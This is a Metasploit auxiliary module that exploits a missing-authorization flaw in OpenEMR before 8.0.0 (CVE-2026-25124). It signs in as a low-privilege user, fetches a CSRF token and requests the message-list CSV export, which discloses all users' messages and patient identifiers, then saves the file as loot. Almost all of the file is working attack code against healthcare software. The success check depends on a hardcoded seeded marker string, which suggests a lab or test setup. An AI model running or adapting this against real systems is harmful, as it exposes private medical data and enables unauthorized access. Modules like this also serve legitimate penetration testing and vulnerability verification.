##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users'
          messages and patient identifiers) with no permission check; only a CSRF token
          gates it. A low-privilege authenticated user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient data.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # module synthesis / amendment
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (low-privilege account)', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('FROM_DATE', [true, 'Report start date', '2000-01-01']),
        OptString.new('TO_DATE', [true, 'Report end date', '2100-12-31'])
      ]
    )
  end

  FAIL_MARKERS = [
    'login_screen.php',
    'not authorized',
    'Access denied',
    'csrfNotVerified',
    'Site ID is missing',
    'session timeout'
  ].freeze

  def transport_ok?(res)
    !res.nil? && !res.code.nil?
  end

  def body_failed?(body)
    return true if body.nil? || body.empty?

    FAIL_MARKERS.any? { |m| body.downcase.include?(m.downcase) }
  end

  # Seed a PHP session by hitting the login screen, then authenticate. OpenEMR 7.0.3+
  # uses a two-phase login: the POST 302s to main.php?token_main=..., and the session is
  # not authenticated until that exact redirect URL is fetched. Returns threaded cookies
  # on success, nil on failure.
  def authenticate
    # Phase 0: seed the PHP session.
    res = send_request_cgi(
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'method' => 'GET',
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless transport_ok?(res)
      print_error('Failed to reach the OpenEMR login screen')
      return nil
    end
    cookies = res.get_cookies

    # Phase 1: post credentials.
    res = send_request_cgi(
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'method' => 'POST',
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless transport_ok?(res)
      print_error('Login request did not complete at the transport level')
      return nil
    end

    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Authentication failed (redirected back to login)')
      return nil
    end
    if body_failed?(res.body) && res.body.to_s.downcase.include?('login_screen.php')
      print_error('Authentication failed')
      return nil
    end

    # Refresh cookies (session id rotates after login).
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Phase 2: finalize the session by fetching main.php?token_main=...
    unless location.include?('token_main')
      print_error('Login did not return a token_main redirect; cannot finalize session')
      return nil
    end

    final = send_request_cgi(
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'method' => 'GET',
      'cookie' => cookies,
      'vars_get' => extract_token_main(location)
    )
    unless transport_ok?(final)
      print_error('Failed to finalize the authenticated session')
      return nil
    end
    new_cookies = final.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    print_good("Authenticated as '#{datastore['USERNAME']}'")
    cookies
  end

  # Parse token_main (and site) out of the login redirect Location header.
  def extract_token_main(location)
    params = { 'site' => datastore['SITE'] }
    if location =~ /token_main=([^&\s]+)/
      params['token_main'] = Rex::Text.uri_decode(Regexp.last_match(1))
    end
    params
  end

  # Fetch a csrf_token_form from the CSRF token source, handling both attribute orders.
  def fetch_csrf_token(cookies)
    sources = [
      ['interface', 'reports', 'message_list.php'],
      ['interface', 'main', 'finder', 'dynamic_finder.php']
    ]

    sources.each do |parts|
      res = send_request_cgi(
        'uri' => normalize_uri(target_uri.path, *parts),
        'method' => 'GET',
        'cookie' => cookies,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless transport_ok?(res) && res.body

      body = res.body
      if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
        return Regexp.last_match(1)
      elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
        return Regexp.last_match(1)
      end
    end

    nil
  end

  def run
    cookies = authenticate
    return unless cookies

    csrf = fetch_csrf_token(cookies)
    if csrf.nil? || csrf.empty?
      print_error('Could not retrieve a csrf_token_form; endpoint may be unreachable or session invalid')
      return
    end
    vprint_status("Retrieved csrf_token_form: #{csrf}")

    res = send_request_cgi(
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'method' => 'POST',
      'cookie' => cookies,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => datastore['FROM_DATE'],
        'form_to_date' => datastore['TO_DATE']
      }
    )

    unless transport_ok?(res)
      print_error('Exploit request did not complete at the transport level')
      return
    end

    body = res.body.to_s

    if FAIL_MARKERS.any? { |m| body.downcase.include?(m.downcase) }
      print_error('Response indicates authorization/CSRF failure or a broken session')
      return
    end

    marker = 'AMNDRLEAKx7'
    unless body.include?(marker)
      print_error("Confirmation marker '#{marker}' not present; target may be patched or not vulnerable")
      return
    end

    print_good('OpenEMR message_list.php missing authorization confirmed (CVE-2026-25124)')
    print_good("Disclosed message-list CSV export contains the seeded marker '#{marker}'")

    sample = body.lines.grep(/#{Regexp.escape(marker)}/).first.to_s.strip
    print_good("Evidence row: #{sample}") unless sample.empty?

    path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      datastore['RHOST'],
      body,
      'message_list.csv',
      'OpenEMR message list CSV export (CVE-2026-25124)'
    )
    print_good("Full disclosed message list saved to: #{path}")
  end
end